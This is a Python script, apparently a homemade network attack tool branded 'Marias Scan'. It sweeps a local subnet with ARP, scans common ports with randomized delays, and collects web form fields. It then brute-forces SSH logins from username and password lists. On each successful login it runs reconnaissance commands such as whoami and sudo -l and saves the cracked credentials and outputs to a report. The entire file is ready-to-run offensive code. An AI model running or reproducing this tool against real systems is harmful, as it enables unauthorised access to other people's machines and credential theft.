from scapy.all import *
from bs4 import BeautifulSoup
from time import sleep
import socket, platform, requests, paramiko
from random import random, randint, sample, shuffle
from datetime import datetime

# Color codes
RED = '\033[91m'
GREEN = '\033[92m'
YELLOW = '\033[93m'
BLUE = '\033[94m'
MAGENTA = '\033[95m'
CYAN = '\033[96m'
WHITE = '\033[97m'
BOLD = '\033[1m'
RESET = '\033[0m'

# Header
ascii_header = f"""{CYAN}{BOLD}
███╗   ███╗ █████╗ ██████╗ ██╗ █████╗ ███████╗    ███████╗ ██████╗ █████╗ ███╗   ██╗
████╗ ████║██╔══██╗██╔══██╗██║██╔══██╗██╔════╝    ██╔════╝██╔════╝██╔══██╗████╗  ██║
██╔████╔██║███████║██████╔╝██║███████║███████╗    ███████╗██║     ███████║██╔██╗ ██║
██║╚██╔╝██║██╔══██║██╔══██╗██║██╔══██║╚════██║    ╚════██║██║     ██╔══██║██║╚██╗██║
██║ ╚═╝ ██║██║  ██║██║  ██║██║██║  ██║███████║    ███████║╚██████╗██║  ██║██║ ╚████║
╚═╝     ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝╚═╝  ╚═╝╚══════╝    ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
{RESET}"""

print(ascii_header)
print(f"\n{YELLOW}{'='*88}{RESET}\n")

ports = [21,22,23,25,27,28,30,31,53,80,137,138,139,143,443,445,3389,5000,3306,79,110,105,2224,14147,9000,8080,8000,8001,8009]
ports = sample(ports, len(ports))
active_host = {}
open_ports = []
commands = ['whoami', 'id', 'uname -r', 'pwd', 'sudo -l']
time_stamp = datetime.now()
forms = {}
ssh_res = {}

# Network scan
def net_addr():
    net_ = input(f"{CYAN}[+] Enter target network address: {RESET}")
    if net_.count('.') == 3:
        net_ = '.'.join(net_.split('.')[:3])
    elif net_.count('.') == 2:
        return net_
    return net_

def timer():
    holder = random() + randint(1,2) * random()
    return holder

print(f"\n{MAGENTA}{BOLD}[☺] Starting network scan | time stamp: {time_stamp}{RESET}\n")
netAddr = net_addr()

for addr in range(254):
    target_ip = f"{netAddr}.{addr}"
    pkt = Ether(dst='ff:ff:ff:ff:ff:ff') / ARP(pdst=target_ip, hwdst='ff:ff:ff:ff:ff:ff')
    arp_pkt = srp1(pkt, timeout=1, verbose=0)
    if arp_pkt:
        print(f"{GREEN}[✓] Host is up --> IP: {BOLD}{arp_pkt.psrc}{RESET}{GREEN}  | MAC: {arp_pkt.hwsrc}{RESET}")
        active_host[arp_pkt.psrc] = arp_pkt.hwsrc

print(f"\n{MAGENTA}{BOLD}[☺] Starting port scan...{RESET}\n")
print(f"{YELLOW}{'='*88}{RESET}")

for target, value in active_host.items():
    print(f"\n{CYAN}[>] Scanning {BOLD}{target}{RESET}{CYAN}  ({value}){RESET}")
    for port in ports:
        sock = socket.socket()
        sock.settimeout(2)
        sleep(timer())
        try:
            data = sock.connect_ex((target, port))
            if data == 0:
                sock.send('knock\r\n'.encode())
                recv_msg = sock.recv(32).decode()
                if recv_msg:
                    print(f"{GREEN}    [✓] Port {BOLD}{port}{RESET}{GREEN} is open -- {recv_msg.strip()}{RESET}")
                    open_ports.append(port)
                else:
                    print(f"    {GREEN}[✓] Port {BOLD}{port}{RESET}{GREEN} is open{RESET}")
                    open_ports.append(port)
        except Exception as err:
            continue

    open_ports = set(open_ports)
    active_host[target] = open_ports

print(f"\n{YELLOW}{'='*88}{RESET}")
print(f"\n{MAGENTA}{BOLD}[*] Starting Web & SSH Analysis..{RESET}\n")
print(f"{YELLOW}{'='*88}{RESET}")

# WEB analysis
for target_ip,open_ports in active_host.items():
    if 80 in open_ports or 443 in open_ports:
        print(f"\n{BLUE} [WEB] Analyzing {target_ip}...{RESET}")
        try:
            res_att = []
            webpage = requests.get(f'http://{target_ip}')
            if webpage.status_code == 200:
                soup = BeautifulSoup(webpage.text, "html.parser")
                for i in soup.find_all("form"):
                    if 'post' == i.get('method'):
                        for input_ in i.find_all("input"):
                            if "" == input_.get("value"):
                                res_att.append(input_.get("name"))
                            elif not input_.get("value"):
                                res_att.append(input_.get("name"))
                if res_att:
                    forms[target_ip] = res_att
                    print(f"    {GREEN}[✓] Form found with fields: {', '.join(res_att)}{RESET}")
                else:
                    print(f"    {MAGENTA}[-] No <form> fields found.{RESET}")
        except Exception as err:
            print(f"    {RED}[✗] Error: {err}{RESET}")

    
# SSH analysis
with open(input(f"{CYAN} [+] Enter a file with username list: {RESET}")) as x:
    usr_list = [line.strip() for line in x]
with open(input(f"{CYAN} [+] Enter a file with password list: {RESET}")) as y:
    pass_list = [line.strip() for line in y]

for target_ip,open_ports in active_host.items():
    if 22 in open_ports:
        print(f"\n{BLUE}[SSH]Attempting authentication on {target_ip}...{RESET}")
        successful_auth = []
        command_output = []
        for p in pass_list:
            for usr in usr_list:
                sleep(timer())
                try:
                    ssh_client = paramiko.SSHClient()
                    ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    ssh_client.load_system_host_keys()
                    ssh_client.connect(target_ip,22,usr,p,timeout=1)
                    print(f"    {GREEN}{BOLD}[✓] SUCCESS: {usr}:{p} ")
                    for command in commands:
                        std_in, std_out, std_err = ssh_client.exec_command(command)
                        if std_out:
                            output = std_out.read().decode()
                            print(f"    {CYAN}└─ {command.split()[0]}: {output.strip()}{RESET} ")
                            successful_auth.append(f"{usr}:{p}")
                            command_output.append(f"{str(command.split()[0])}: {output}")
                    ssh_client.close()
                except Exception as err:
                    pass
        if successful_auth:
            ssh_res[target_ip] = {"successful_auth":list(set(successful_auth)), "command_output":command_output}


print(f"\n{YELLOW}{'='*88}{RESET}")
print(f"\n{GREEN}{BOLD}[✓] Scan complete!{RESET}\n")
print(f"{YELLOW}{'='*88}{RESET}\n")

file = input(f"{MAGENTA}Please enter a file name to save the results: {RESET}")

with open(file,"w") as f:
    f.write("=" * 88 + "\n")
    f.write("                             MARIAS SCAN - RESULTS\n")
    f.write("=" * 88 + "\n\n")
    
    f.write("┌─ DISCOVERED HOSTS\n")
    f.write("│\n")
    for host, ports in active_host.items():
        f.write(f"├─ {host}\n")
        if ports:
            f.write(f"│  └─ Open Ports: {', '.join(map(str, sorted(ports)))}\n")
        else:
            f.write(f"│  └─ No open ports detected\n")
        f.write("│\n")
    f.write("\n")
    
    if forms:
        f.write("┌─ WEB FORMS DETECTED\n")
        f.write("│\n")
        for ip, fields in forms.items():
            f.write(f"├─ Host: {ip}\n")
            f.write(f"│  └─ Form Fields: {', '.join(fields)}\n")
            f.write("│\n")
        f.write("\n")
    else:
        f.write("┌─ WEB FORMS DETECTED\n")
        f.write("│  └─ No forms detected\n\n")
    
    if ssh_res:
        f.write("┌─ SSH AUTHENTICATION RESULTS\n")
        f.write("│\n")
        for ip, results in ssh_res.items():
            f.write(f"├─ Host: {ip}\n")
            f.write("│\n")
            f.write("│  ├─ Successful Credentials:\n")
            for cred in results["successful_auth"]:
                f.write(f"│  │  └─ {cred}\n")
            f.write("│\n")
            f.write("│  ├─ Command Outputs:\n")
            for output in results["command_output"]:
                cmd, result = output.split(":", 1)
                f.write(f"│  │  ├─ {cmd}:\n")
                for line in result.strip().split('\n'):
                    f.write(f"│  │  │  {line}\n")
            f.write("│\n")
        f.write("\n")
    else:
        f.write("┌─ SSH AUTHENTICATION RESULTS\n")
        f.write("│  └─ No successful authentications\n\n")
    
    f.write("=" * 88 + "\n")
    f.write("                                END OF REPORT\n")
    f.write("=" * 88 + "\n")

print(f"{GREEN}[✓] Results saved to {BOLD}{file}{RESET}\n")

